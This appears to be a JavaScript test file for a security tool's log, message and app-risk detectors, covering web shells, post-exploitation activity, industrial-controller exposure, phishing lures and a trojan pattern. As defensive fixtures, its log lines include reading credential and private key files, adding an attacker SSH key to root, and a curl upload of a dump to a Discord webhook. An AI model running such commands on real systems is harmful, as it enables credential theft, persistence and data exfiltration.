// BlackSwan 1.4.5: Intrusion Watch (web shells, post-exploitation, industrial controllers), refund and trojan lures, TZRat pattern.
import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeLogs, webShellKind, commandBurst, isPrivateIp, ICS_PORTS } from '../www/artex.js';
import { analyzeMsg, analyzeURL } from '../www/engine.js';
import { remoteControlRisk } from '../www/phonerisk.js';
import { SCAMS } from '../www/scams.js';

const T0 = Date.UTC(2026, 11, 1, 10, 0, 0);
const clf = (ip, t, method, path, status = 200, ua = 'Mozilla/5.0') => {
  const d = new Date(t); const p = (n) => String(n).padStart(2, '0');
  return `${ip} - - [${p(d.getUTCDate())}/Dec/2026:${p(d.getUTCHours())}:${p(d.getUTCMinutes())}:${p(d.getUTCSeconds())} +0000] "${method} ${path} HTTP/1.1" ${status} 512 "-" "${ua}"`;
};
const titles = (log) => analyzeLogs(log).findings.map((f) => `${f.lv}:${f.title}`).join('|');
const iso = (ms) => new Date(T0 + ms).toISOString();

test('web shells in upload folders, zz implants and command parameters', () => {
  assert.equal(webShellKind('/wp-content/uploads/2026/12/x.php'), 'upload');
  assert.equal(webShellKind('/zzcache.php'), 'zz');
  assert.equal(webShellKind('/admin/tool.jsp?cmd=id'), 'cmd');
  assert.equal(webShellKind('/uploads/photo.jpg'), null);
  assert.equal(webShellKind('/index.php?page=2'), null);
  const t = titles([clf('198.51.100.8', T0, 'POST', '/uploads/avatar.php', 200), clf('198.51.100.8', T0 + 900, 'GET', '/zz1.php', 200)].join('\n'));
  assert.match(t, /4:Web shell in use: \/uploads\/avatar\.php/);
  assert.match(t, /4:Web shell in use: \/zz1\.php/);
});
test('blocked or missing web-shell requests and normal pages do not trigger', () => {
  const t = titles([clf('198.51.100.8', T0, 'GET', '/uploads/avatar.php', 404), clf('203.0.113.4', T0 + 1000, 'GET', '/uploads/photo.jpg'), clf('203.0.113.4', T0 + 2000, 'GET', '/index.php?page=2')].join('\n'));
  assert.doesNotMatch(t, /Web shell/);
});
test('web server process running bursts of shell commands', () => {
  const L = []; for (let i = 0; i < 25; i++) L.push(`${iso(i * 2000)} proc parent=php-fpm8.2 user=www-data child=/bin/sh -c "echo ==${i}==; id; uname -a; cat /proc/version #${i}"`);
  assert.match(titles(L.join('\n')), /4:Web server running shell commands/);
  assert.equal(commandBurst([[0, 'a'], [1000, 'b'], [120e3, 'c']]), 2);
});
test('a build tool starting a couple of shells is not flagged', () => {
  const L = [`${iso(0)} node npm run build: sh -c "vite build"`, `${iso(5000)} node npm run test: sh -c "node --test"`];
  assert.doesNotMatch(titles(L.join('\n')), /Web server running shell commands/);
});
test('credential files, SSH key added, privilege checks and webhook uploads', () => {
  const L = [
    `${iso(0)} exec www-data: cat /var/www/html/wp-config.php`,
    `${iso(1000)} exec www-data: grep -r DB_PASSWORD /var/www`,
    `${iso(2000)} exec www-data: cat /home/deploy/.ssh/id_rsa`,
    `${iso(3000)} exec www-data: sudo -n -l`,
    `${iso(4000)} exec www-data: find / -perm -4000 -type f`,
    `${iso(5000)} exec root: echo ssh-ed25519 AAAAC3Nza attacker >> /root/.ssh/authorized_keys`,
    `${iso(6000)} exec www-data: curl -s -F file=@/tmp/dump.tgz https://discord.com/api/webhooks/1/abc`,
  ];
  const t = titles(L.join('\n'));
  assert.match(t, /3:Credential and key files being read/);
  assert.match(t, /4:SSH key added/);
  assert.match(t, /3:Privilege escalation checks/);
  assert.match(t, /4:Files sent to a public webhook: discord\.com\/api\/webhooks/);
});
test('ordinary admin work stays quiet', () => {
  const L = [`${iso(0)} exec admin: cat ~/.ssh/id_rsa.pub`, `${iso(1000)} exec admin: sudo systemctl restart nginx`, `${iso(2000)} exec ci: curl -X POST -d '{"text":"deploy ok"}' https://hooks.slack.com/services/T/B/x`];
  const t = titles(L.join('\n'));
  assert.doesNotMatch(t, /Credential|SSH key added|Privilege|public webhook/);
});
test('industrial controllers reached from the internet are critical; internal HMI traffic is not', () => {
  assert.equal(ICS_PORTS[502], 'Modbus'); assert.equal(ICS_PORTS[44818], 'EtherNet/IP (CIP)');
  assert.ok(isPrivateIp('10.1.2.3') && isPrivateIp('192.168.0.9') && isPrivateIp('172.20.0.1') && !isPrivateIp('141.11.164.153'));
  assert.match(titles('Dec  3 10:00:01 fw kernel: [UFW ALLOW] SRC=141.11.164.153 DST=10.0.5.20 PROTO=TCP DPT=44818'), /4:Internet traffic reaching industrial controllers from 141\.11\.164\.153/);
  assert.match(titles('Dec  3 10:00:01 fw kernel: [UFW BLOCK] SRC=198.51.100.66 DST=10.0.5.20 PROTO=TCP DPT=502'), /2:Industrial protocol probes blocked/);
  const sweep = []; for (let i = 1; i <= 6; i++) sweep.push(`SRC=10.0.0.9 DST=10.0.5.${i} PROTO=TCP DPT=502`);
  assert.match(titles(sweep.join('\n')), /3:Industrial protocol sweep from 10\.0\.0\.9/);
  const hmi = []; for (let i = 0; i < 20; i++) hmi.push(`SRC=10.0.0.5 DST=10.0.5.10 PROTO=TCP DPT=502`);
  assert.doesNotMatch(titles(hmi.join('\n')), /Industrial|controllers/);
});
test('new attack-server indicators from the watch list', () => {
  assert.match(titles(`${iso(0)} dns query internet-money.xyz from 10.0.0.4`), /4:Known attack server domain: internet-money\.xyz/);
  assert.match(titles(clf('2.26.80.51', T0, 'GET', '/')), /4:Known ARTEX infrastructure: 2\.26\.80\.51/);
});
test('refund phishing is caught, a genuine refund notice is not', () => {
  const bad = analyzeMsg('Manage My Health: you are eligible for a $75 refund. Click the link and confirm your card details to receive it.');
  assert.ok(bad.rules.includes('refund_lure')); assert.ok(bad.prob >= 0.75, String(bad.prob));
  const ok = analyzeMsg('Your refund has been processed and will appear on your original payment method in 3-5 days.');
  assert.ok(!ok.rules.includes('refund_lure')); assert.ok(ok.prob < 0.15);
  assert.ok(analyzeURL('https://managemyhealth-refund.com/claim').prob >= 0.4);
  assert.ok(analyzeURL('https://app.managemyhealth.co.nz/').prob < 0.15);
});
test('accessibility and .apk lures are caught; accessibility help text is not', () => {
  assert.ok(analyzeMsg('To finish the Chrome update, turn on Accessibility for the app.').rules.includes('accessibility_lure'));
  assert.ok(analyzeMsg('Download the new version: install update.apk and allow unknown sources').rules.includes('sideload'));
  const help = analyzeMsg('You can enable accessibility features like larger text in Settings.');
  assert.deepEqual(help.rules, []);
});
test('TZRat-style remote-control pattern on a sideloaded app', () => {
  const app = { accessibility: true, deviceAdmin: true, permissions: ['SYSTEM_ALERT_WINDOW'] };
  const r = remoteControlRisk(app, true, { usbDebugging: true });
  assert.equal(r.level, 3); assert.match(r.why[0], /remote-control trojan pattern/); assert.match(r.why[0], /debugging/);
  assert.equal(remoteControlRisk(app, false, {}).level, 0, 'store apps are not flagged by this pattern');
  assert.equal(remoteControlRisk({ accessibility: true, permissions: [] }, true, {}).level, 0, 'accessibility alone is not enough');
  assert.equal(remoteControlRisk({ ...app, system: true }, true, {}).level, 0);
});
test('scam library covers the new threats', () => {
  const names = SCAMS.map((s) => s[0]).join('|');
  assert.match(names, /Refund and rebate phishing/); assert.match(names, /TZRat/); assert.match(names, /Web-shell/); assert.match(names, /industrial controllers/);
});
